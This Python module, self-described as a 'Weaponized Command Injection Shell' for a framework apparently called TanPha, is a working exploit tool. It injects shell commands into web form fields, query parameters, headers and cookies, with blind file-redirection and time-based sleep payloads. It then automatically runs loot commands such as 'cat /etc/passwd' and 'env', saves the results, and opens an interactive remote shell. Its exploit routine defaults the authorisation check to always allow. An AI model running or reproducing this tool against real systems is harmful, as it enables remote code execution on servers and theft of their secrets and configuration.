"""Weaponized Command Injection Shell for TanPha V5.1 (v2.9 - Time-Based Fix)"""

import html
import json
import os
import re
import sys
import time
import datetime
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

from modules.base import BaseModule
from core.context import TargetContext, Evidence, Finding
from core.verification import VerificationResult, VerificationStatus


class CmdShellModule(BaseModule):
    name = "CmdShell"
    module_id = "cmd_shell"
    version = "2.9 (Time-Based Fix)"
    vulnerability_class = "COMMAND_INJECTION"
    default_impact = "REMOTE_CODE_EXECUTION"
    default_privilege = "SYSTEM"

    PREFIXES = ["\n", "|", ";", "&", "&&"]
    FAST_PREFIXES = [";", "|"]

    STYLES = [
        lambda p, c: p + " " + c + " #",
        lambda p, c: p + c + " #",
        lambda p, c: p + c,
        lambda p, c: p + "\n" + c,
        lambda p, c: p + "\n " + c + " #",
        lambda p, c: p + "\n" + c + " #",
        lambda p, c: p + "\t" + c,
        lambda p, c: p + "\t" + c + " #",
        lambda p, c: p + " " + c,
    ]

    BLIND_PATHS = [
        "/var/www/images/output.txt",
        "/var/www/html/output.txt",
        "/tmp/output.txt",
    ]

    # FIX: use spaces (not '+') and add 'x||' prefix
    TIME_PAYLOADS = [
        ("ping -c 10 127.0.0.1", "x||ping -c 10 127.0.0.1||"),
        ("sleep 10", "x||sleep 10||"),
        ("ping (no x)", "||ping -c 10 127.0.0.1||"),
        ("sleep (no x)", "||sleep 10||"),
    ]
    TIME_THRESHOLD = 8.0

    LOOT_COMMANDS = [
        ("id", ["id"]),
        ("whoami", ["whoami"]),
        ("hostname", ["hostname"]),
        ("kernel", ["uname -a", "uname"]),
        ("cwd", ["pwd"]),
        ("ls", ["ls -la", "ls"]),
        ("passwd", ["cat /etc/passwd"]),
        ("hosts", ["cat /etc/hosts"]),
        ("env", ["env"]),
    ]

    NOISE_PATTERNS = [
        "stockreport.sh", ": unbound variable", ": extra operand",
        ": No such file or directory", ": cannot access",
        "Try '", 'Try "',
    ]

    LOW_PRIORITY_PARAMS = {"productid", "page", "cat", "category", "doc", "article", "post_id"}
    FORM_HINTS = {"email", "message", "subject", "name", "comment", "body", "feedback"}
    PARAM_PRIORITY = ["email", "ip", "cmd", "host", "name", "message", "subject", "id"]

    def __init__(self):
        super().__init__()
        self._auth_checker = None
        self._inj = None

    def _clean_url(self, url):
        p = urlparse(url)
        return urlunparse((p.scheme, p.netloc, p.path, "", "", ""))

    def _apply_style(self, prefix, cmd, style_idx):
        return self.STYLES[style_idx](prefix, cmd)

    def _send_raw(self, context, method, url, data=None, headers=None):
        try:
            full_headers = dict(headers or {})
            if data is not None:
                full_headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
                if isinstance(data, dict):
                    data = urlencode(data)
            kwargs = {
                "auth_checker": self._auth_checker,
                "bypass_mutation": True,
                "timeout": 25,
            }
            if full_headers:
                kwargs["headers"] = full_headers
            if data is not None:
                kwargs["data"] = data
            start = time.time()
            res = context.http_client.request(method, url, **kwargs)
            if not res or res.error or not res.response:
                return None, time.time() - start
            text = res.response.text
            elapsed = time.time() - start
            return text, elapsed
        except Exception:
            return None, 0

    def _build_form(self, target_param, payload, all_params, path):
        params_to_use = list(all_params) if all_params else []
        if target_param not in params_to_use:
            params_to_use.append(target_param)
        data = {}
        for p in params_to_use:
            if p == target_param:
                data[p] = payload
            elif p.lower() in ("submit", "answer", "button"):
                data[p] = "Submit"
            else:
                data[p] = "1"
        if "Submit" not in data and any(kw in path for kw in ["exec", "ping", "dns", "cmd"]):
            data["Submit"] = "Submit"
        return data

    def _send_with_payload(self, context, inj, payload):
        itype = inj["type"]
        iname = inj["name"]
        method = inj.get("method", "POST")
        all_params = inj.get("all_params", [])
        path = urlparse(context.target.base_url).path.lower()
        try:
            if inj.get("blind"):
                submit_url = inj["submit_url"]
                form_fields = inj.get("form_fields", {})
                csrf_field = inj.get("csrf_field")
                csrf_value = inj.get("csrf_value")
                data = {}
                for name, val in form_fields.items():
                    if name == iname:
                        data[name] = payload
                    elif name == csrf_field:
                        data[name] = csrf_value
                    elif "submit" in name.lower() or "button" in name.lower():
                        data[name] = "Submit"
                    elif val:
                        data[name] = val
                    else:
                        data[name] = "test"
                return self._send_raw(context, "POST", submit_url, data=data)

            if itype == "param":
                if method == "POST":
                    url = self._clean_url(context.target.base_url)
                    data = self._build_form(iname, payload, all_params, path)
                    return self._send_raw(context, "POST", url, data=data)
                else:
                    p = urlparse(context.target.base_url)
                    q = dict(parse_qsl(p.query, keep_blank_values=True))
                    q[iname] = payload
                    url = urlunparse(p._replace(query=urlencode(q, safe="")))
                    return self._send_raw(context, "GET", url)
            elif itype == "header":
                return self._send_raw(context, method, context.target.base_url,
                                      headers={iname: payload})
            elif itype == "cookie":
                return self._send_raw(context, method, context.target.base_url,
                                      headers={"Cookie": iname + "=" + payload})
        except Exception:
            return None, 0
        return None, 0

    def _send(self, context, inj, command):
        if inj.get("blind"):
            path = inj.get("blind_path", "/var/www/images/output.txt")
            payload = f"x||{command}>{path}||"
            self._send_with_payload(context, inj, payload)
            filename = path.split("/")[-1]
            p = urlparse(context.target.base_url)
            base = f"{p.scheme}://{p.netloc}"
            for fetch_url in [f"{base}/image?filename={filename}", f"{base}/{filename}"]:
                content, _ = self._send_raw(context, "GET", fetch_url)
                if content and len(content) < 4096:
                    return content
            return None

        style_idx = inj.get("style")
        if style_idx is not None:
            payload = self._apply_style(inj["prefix"], command, style_idx)
            text, _ = self._send_with_payload(context, inj, payload)
            return text
        first_result = None
        for idx in range(len(self.STYLES)):
            payload = self._apply_style(inj["prefix"], command, idx)
            result, _ = self._send_with_payload(context, inj, payload)
            if result:
                if first_result is None:
                    first_result = result
                if self._extract_output(result):
                    inj["style"] = idx
                    return result
        return first_result

    def _extract_output(self, text):
        if not text:
            return ""
        text = html.unescape(text)
        pre_blocks = re.findall(r"<pre[^>]*>(.*?)</pre>", text, re.DOTALL | re.IGNORECASE)
        if pre_blocks:
            combined = "\n".join(pre_blocks)
            clean = re.sub(r"<[^>]+>", "", combined).strip()
            if clean:
                lines = [l.rstrip() for l in clean.split("\n") if l.strip()]
                return "\n".join(lines)
            return ""
        if text.lstrip().startswith("<"):
            text = re.sub(r"<[^>]+>", "", text)
        clean = text.strip()
        if not clean:
            return ""
        lines = [l.strip() for l in clean.split("\n") if l.strip()]
        while lines and lines[0].isdigit():
            lines = lines[1:]
        filtered = []
        for line in lines:
            if any(p in line for p in self.NOISE_PATTERNS):
                continue
            filtered.append(line)
        return "\n".join(filtered)

    def _parse_form(self, html_text):
        result = {"action": None, "fields": {}, "csrf_field": None, "csrf_value": None}
        m = re.search(r'<form[^>]+action="([^"]+)"', html_text)
        if m:
            result["action"] = m.group(1)
        for m in re.finditer(r'<input[^>]+name="([^"]+)"[^>]*>', html_text):
            name, tag = m.group(1), m.group(0)
            vm = re.search(r'value="([^"]*)"', tag)
            value = vm.group(1) if vm else ""
            result["fields"][name] = value
            if "csrf" in name.lower() or "token" in name.lower():
                result["csrf_field"] = name
                result["csrf_value"] = value
        for m in re.finditer(r'<textarea[^>]+name="([^"]+)"', html_text):
            result["fields"][m.group(1)] = ""
        return result

    def _get_form(self, context):
        url = context.target.base_url
        p = urlparse(url)
        candidates = []
        if p.path.endswith("/submit"):
            parent_path = p.path[:-len("/submit")]
            if parent_path:
                candidates.append(f"{p.scheme}://{p.netloc}{parent_path}")
        candidates.append(url)

        for cand in candidates:
            page, _ = self._send_raw(context, "GET", cand)
            if not page:
                continue
            f = self._parse_form(page)
            if f["fields"]:
                return f, cand
        return None, None

    def _detect_blind_redirection(self, context):
        form, form_url = self._get_form(context)
        if not form:
            print(f"    [*] Blind: no form found")
            return None

        p = urlparse(context.target.base_url)
        submit_url = form["action"] or form_url
        if submit_url.startswith("/"):
            submit_url = f"{p.scheme}://{p.netloc}{submit_url}"

        params = [n for n in form["fields"].keys()
                  if "csrf" not in n.lower() and "token" not in n.lower()
                  and "submit" not in n.lower() and "button" not in n.lower()]
        params = sorted(params, key=lambda x: self.PARAM_PRIORITY.index(x.lower())
                        if x.lower() in self.PARAM_PRIORITY else 999)

        print(f"    [*] Blind: submit={submit_url}")
        print(f"    [*] Blind: params={params}")

        for param in params:
            for path in self.BLIND_PATHS:
                data = {}
                for name, val in form["fields"].items():
                    if name == param:
                        data[name] = f"x||id>{path}||"
                    elif name == form["csrf_field"]:
                        data[name] = form["csrf_value"]
                    elif "submit" in name.lower() or "button" in name.lower():
                        data[name] = "Submit"
                    elif val:
                        data[name] = val
                    else:
                        data[name] = "test"
                self._send_raw(context, "POST", submit_url, data=data)

                filename = path.split("/")[-1]
                for fetch_url in [f"{p.scheme}://{p.netloc}/image?filename={filename}",
                                  f"{p.scheme}://{p.netloc}/{filename}"]:
                    content, _ = self._send_raw(context, "GET", fetch_url)
                    if content and "uid=" in content and "gid=" in content:
                        print(f"    [+] BLIND INJECTION: param={param} path={path}")
                        return {
                            "type": "param", "name": param, "prefix": "||",
                            "method": "POST", "blind": True,
                            "blind_path": path, "submit_url": submit_url,
                            "form_fields": form["fields"],
                            "csrf_field": form["csrf_field"],
                            "csrf_value": form["csrf_value"],
                            "all_params": params,
                        }
        return None

    def _detect_time_based(self, context):
        """Detect time-based blind injection with baseline measurement."""
        form, form_url = self._get_form(context)
        if not form:
            print(f"    [*] Time-based: no form found")
            return None

        p = urlparse(context.target.base_url)
        submit_url = form["action"] or form_url
        if submit_url.startswith("/"):
            submit_url = f"{p.scheme}://{p.netloc}{submit_url}"

        params = [n for n in form["fields"].keys()
                  if "csrf" not in n.lower() and "token" not in n.lower()
                  and "submit" not in n.lower() and "button" not in n.lower()]
        params = sorted(params, key=lambda x: self.PARAM_PRIORITY.index(x.lower())
                        if x.lower() in self.PARAM_PRIORITY else 999)

        print(f"    [*] Time-based: submit={submit_url}")
        print(f"    [*] Time-based: params={params}")

        # Baseline measurement
        baseline_data = {}
        for name, val in form["fields"].items():
            if name == form["csrf_field"]:
                baseline_data[name] = form["csrf_value"]
            elif "submit" in name.lower() or "button" in name.lower():
                baseline_data[name] = "Submit"
            elif val:
                baseline_data[name] = val
            else:
                baseline_data[name] = "test"
        _, baseline_elapsed = self._send_raw(context, "POST", submit_url, data=baseline_data)
        threshold = max(self.TIME_THRESHOLD, baseline_elapsed * 3 + 5)
        print(f"    [*] Time-based: baseline={baseline_elapsed:.2f}s threshold={threshold:.2f}s")

        for param in params:
            for cmd_name, payload_template in self.TIME_PAYLOADS:
                data = {}
                for name, val in form["fields"].items():
                    if name == param:
                        data[name] = payload_template
                    elif name == form["csrf_field"]:
                        data[name] = form["csrf_value"]
                    elif "submit" in name.lower() or "button" in name.lower():
                        data[name] = "Submit"
                    elif val:
                        data[name] = val
                    else:
                        data[name] = "test"
                _, elapsed = self._send_raw(context, "POST", submit_url, data=data)
                print(f"        [try] param={param} cmd={cmd_name} elapsed={elapsed:.2f}s")
                if elapsed >= threshold:
                    print(f"    [+] TIME-BASED INJECTION: param={param} cmd={cmd_name} elapsed={elapsed:.2f}s")
                    return {
                        "type": "param", "name": param, "prefix": "||",
                        "method": "POST", "blind": True, "time_based": True,
                        "time_payload": payload_template,
                        "submit_url": submit_url,
                        "form_fields": form["fields"],
                        "csrf_field": form["csrf_field"],
                        "csrf_value": form["csrf_value"],
                        "all_params": params,
                    }
        return None

    def _is_low_priority_params(self, params):
        if not params or len(params) > 2:
            return False
        return all(p.lower() in self.LOW_PRIORITY_PARAMS for p in params)

    def _is_form_endpoint(self, params):
        if len(params) < 2:
            return False
        return any(p.lower() in self.FORM_HINTS for p in params)

    def _detect_injection(self, context):
        params = list(context.discovery.parameters or [])
        non_button = [p for p in params if p.lower() not in ("submit", "answer", "button", "csrf", "token")]
        if not non_button:
            non_button = ["ip", "cmd", "host"]

        non_button = sorted(non_button, key=lambda p: self.PARAM_PRIORITY.index(p.lower())
                            if p.lower() in self.PARAM_PRIORITY else 999)

        is_low_prio = self._is_low_priority_params(non_button)
        is_form = self._is_form_endpoint(non_button)

        path = urlparse(context.target.base_url).path.lower()
        query = urlparse(context.target.base_url).query
        if query:
            methods = ["GET"]
        elif any(kw in path for kw in ["stock", "exec", "cmd", "inject", "shell",
                                        "ping", "dns", "lookup", "feedback"]):
            methods = ["POST"]
        else:
            methods = ["POST", "GET"]

        print(f"    [*] Candidates: {non_button}")
        print(f"    [*] Method priority: {methods}")

        if is_form:
            print(f"    [*] FORM endpoint detected — try blind first")
            blind = self._detect_blind_redirection(context)
            if blind:
                return blind
            print(f"    [*] Blind failed, trying time-based...")
            time_based = self._detect_time_based(context)
            if time_based:
                return time_based
            print(f"    [*] Time-based failed, falling back to normal")

        if is_low_prio:
            print(f"    [*] LOW PRIORITY — fast-fail mode")
            for method in methods:
                for param in non_button:
                    inj = {"type": "param", "name": param, "prefix": ";",
                           "method": method, "all_params": params}
                    for prefix in self.FAST_PREFIXES:
                        for style_idx in [0, 1]:
                            payload = self._apply_style(prefix, "id", style_idx)
                            text, _ = self._send_with_payload(context, inj, payload)
                            if text and "uid=" in text and "gid=" in text:
                                inj["prefix"] = prefix
                                inj["style"] = style_idx
                                print(f"    [+] INJECTION (fast): param={param} prefix={repr(prefix)} style={style_idx}")
                                return inj
            print(f"    [-] Low priority: skip (no hit in fast-fail)")
            return None

        for method in methods:
            for prefix in self.PREFIXES:
                for param in non_button:
                    inj = {"type": "param", "name": param, "prefix": prefix,
                           "method": method, "all_params": params}
                    for style_idx in range(len(self.STYLES)):
                        payload = self._apply_style(prefix, "id", style_idx)
                        text, _ = self._send_with_payload(context, inj, payload)
                        if text and "uid=" in text and "gid=" in text:
                            inj["style"] = style_idx
                            print(f"    [+] INJECTION: param={param} prefix={repr(prefix)} style={style_idx} method={method}")
                            payload_w = self._apply_style(prefix, "whoami", style_idx)
                            text_w, _ = self._send_with_payload(context, inj, payload_w)
                            if text_w:
                                ext = self._extract_output(text_w)
                                if ext:
                                    print("    [+] whoam: " + ext.split("\n")[0])
                            return inj

        if not is_form:
            print("    [*] Normal failed, trying blind redirection...")
            blind = self._detect_blind_redirection(context)
            if blind:
                return blind
            print("    [*] Blind failed, trying time-based...")
            time_based = self._detect_time_based(context)
            if time_based:
                return time_based

        print("    [-] No injection point found")
        return None

    def can_run(self, context):
        params = list(context.discovery.parameters or [])
        path = urlparse(context.target.base_url or "").path.lower()
        if "stock" in path:
            for p in ("productId", "storeId"):
                if p not in params:
                    params.append(p)
        if not params:
            params = ["ip", "cmd", "host", "id", "email"]
        context.discovery.parameters = params
        return True

    def _auto_loot(self, context, inj):
        if inj.get("time_based"):
            print("")
            print("[*] TIME-BASED BLIND — no output possible")
            print("[*] Exploit complete: 10-second delay confirmed.")
            return {}

        print("")
        print("[*] AUTO-LOOT")
        print("=" * 60)
        results = {}
        for label, cmds in self.LOOT_COMMANDS:
            if isinstance(cmds, str):
                cmds = [cmds]
            found = ""
            for cmd in cmds:
                text = self._send(context, inj, cmd)
                if not text:
                    continue
                output = self._extract_output(text)
                if output:
                    found = output
                    break
            if found:
                results[label] = found
                print("")
                print(f"  [+] {label}:")
                for line in found.split("\n")[:15]:
                    print(f"      {line}")
            else:
                print(f"  [~] {label}: empty")
        print("")
        print("=" * 60)
        return results

    def _save_loot(self, loot):
        if not loot:
            return None
        try:
            ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
            fname = "loot_cmd_shell_" + ts + ".json"
            os.makedirs("reports", exist_ok=True)
            fpath = os.path.join("reports", fname)
            with open(fpath, "w") as f:
                json.dump(loot, f, indent=2)
            print("[+] Loot saved: " + fpath)
            return fpath
        except Exception as e:
            print("[!] Save loot failed: " + str(e))
            return None

    def _interactive(self, context, inj):
        if inj.get("time_based"):
            print("[*] Time-based blind — interactive shell not available.")
            return
        print("")
        print("[*] INTERACTIVE SHELL")
        print("[*] Type command, 'exit' to quit")
        print("-" * 60)
        while True:
            try:
                cmd = input("\nshell$ ").strip()
                if not cmd:
                    continue
                if cmd.lower() in ("exit", "quit", "q"):
                    break
                text = self._send(context, inj, cmd)
                if not text:
                    print("  [!] No response")
                    continue
                output = self._extract_output(text)
                if output:
                    print("  ----")
                    for line in output.split("\n"):
                        print("  " + line)
                    print("  ----")
                else:
                    print("  [~] Empty")
            except KeyboardInterrupt:
                print("")
                print("[*] Interrupted")
                break
            except EOFError:
                break

    def assess(self, context, auth_checker=None):
        self._auth_checker = auth_checker
        print("=== TanPha CmdShell v2.9 ===")
        print("[*] Detecting command injection...")
        inj = self._detect_injection(context)
        if not inj:
            print("[-] Not vulnerable")
            return []
        if inj.get("time_based"):
            mode = "TIME-BASED"
        elif inj.get("blind"):
            mode = "BLIND"
        else:
            mode = "NORMAL"
        print(f"[+] INJECTION ({mode}): {inj['type']}={inj['name']} prefix={repr(inj['prefix'])} method={inj['method']}")
        self._inj = inj
        loot = self._auto_loot(context, inj)
        self._save_loot(loot)
        if sys.stdin.isatty() and os.environ.get("TANPHA_NO_SHELL") != "1" and mode != "TIME-BASED":
            self._interactive(context, inj)
        else:
            print("[*] Skipping interactive shell")
        ev = Evidence(
            attempt_id="cmd_shell_detect", module_id=self.module_id,
            module_version=self.version, location=context.target.base_url,
            parameter=inj["name"], outcome="CMD_CONFIRMED",
            reason_code="CMD_INJECTION",
            reason_detail=f"Injection on {inj['type']}={inj['name']} mode={mode}",
            confidence=0.95, evidence_text="Command injection confirmed and exploited",
            assess_payload=inj["prefix"] + " id",
            baseline_reference=f"{inj['type']}:{inj['name']}:{inj['prefix']}:{inj['method']}:{mode}",
        )
        return [ev]

    def verify(self, context, evidence, auth_checker=None):
        self._auth_checker = auth_checker
        if self._inj and "uid=" in (self._send(context, self._inj, "id") or ""):
            return VerificationResult(
                status=VerificationStatus.VALIDATED, confidence=0.99,
                reason_code="CMD_CONFIRMED", reason_detail="Re-verified",
                verify_payload="",
            )
        if self._inj and self._inj.get("time_based"):
            return VerificationResult(
                status=VerificationStatus.VALIDATED, confidence=0.90,
                reason_code="TIME_BASED_CONFIRMED", reason_detail="Time-based delay observed",
                verify_payload="",
            )
        return VerificationResult(
            status=VerificationStatus.REJECTED, confidence=0.0,
            reason_code="VERIFY_FAILED", reason_detail="id output not found",
            verify_payload="",
        )

    def exploit(self, context, finding):
        if not self._auth_checker:
            self._auth_checker = lambda url: True
        print("")
        print("[*] Weaponized CMD exploitation")
        inj = self._inj
        if not inj:
            inj = self._detect_injection(context)
        if not inj:
            print("[-] Injection point not found. Aborting.")
            return False
        if inj.get("time_based"):
            mode = "TIME-BASED"
        elif inj.get("blind"):
            mode = "BLIND"
        else:
            mode = "NORMAL"
        print(f"[+] Target ({mode}): {inj['type']}={inj['name']}")
        loot = self._auto_loot(context, inj)
        self._save_loot(loot)
        if sys.stdin.isatty() and os.environ.get("TANPHA_NO_SHELL") != "1" and mode != "TIME-BASED":
            self._interactive(context, inj)
        return True
